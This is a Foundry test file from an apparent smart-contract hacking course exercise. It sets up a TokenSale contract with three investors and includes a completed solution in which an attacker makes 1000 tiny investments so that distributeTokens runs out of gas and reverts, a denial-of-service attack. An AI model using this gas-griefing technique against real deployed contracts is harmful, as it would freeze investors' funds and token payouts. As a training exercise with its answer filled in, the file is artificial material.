// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/Vm.sol";
import "../../src/dos-1/TokenSale.sol";

contract TestDOS1 is Test {

    uint256 constant ATTACKER_BALANCE = 1 ether;
    uint256 constant USER1_INVESTMENT = 5 ether;
    uint256 constant USER2_INVESTMENT = 15 ether;
    uint256 constant USER3_INVESTMENT = 23 ether;

    address deployer = makeAddr("deployer");
    address user1 = makeAddr("user1");
    address user2 = makeAddr("user2");
    address user3 = makeAddr("user3");
    address attacker = makeAddr("attacker");

    TokenSale tokenSale;

    function setUp() public {
        /** SETUP EXERCISE - DON'T CHANGE ANYTHING HERE */

        // Deploy the token sale contract
        vm.prank(deployer);
        tokenSale = new TokenSale();

        // Deal ETH to users and make them invest
        vm.deal(user1, USER1_INVESTMENT);
        vm.prank(user1);
        tokenSale.invest{value: USER1_INVESTMENT}();

        vm.deal(user2, USER2_INVESTMENT);
        vm.prank(user2);
        tokenSale.invest{value: USER2_INVESTMENT}();

        vm.deal(user3, USER3_INVESTMENT);
        vm.prank(user3);
        tokenSale.invest{value: USER3_INVESTMENT}();

        // Deal ETH to attacker
        vm.deal(attacker, ATTACKER_BALANCE);

        // Check that the users have the correct amount of tokens
        assertEq(tokenSale.claimable(user1, 0), USER1_INVESTMENT * 5);
        assertEq(tokenSale.claimable(user2, 0), USER2_INVESTMENT * 5);
        assertEq(tokenSale.claimable(user3, 0), USER3_INVESTMENT * 5);
    }

    function testDosAttack() public {
        /** CODE YOUR SOLUTION HERE */
        
        vm.startPrank(attacker);
        for (uint i = 0; i < 1000; i++){
        tokenSale.invest{value: 0.00000001 ether}();
        }
        vm.stopPrank();

        /** SUCCESS CONDITIONS */

		// DOS to distributeTokens
        vm.startPrank(deployer);
        vm.expectRevert();
        tokenSale.distributeTokens();
    }
}
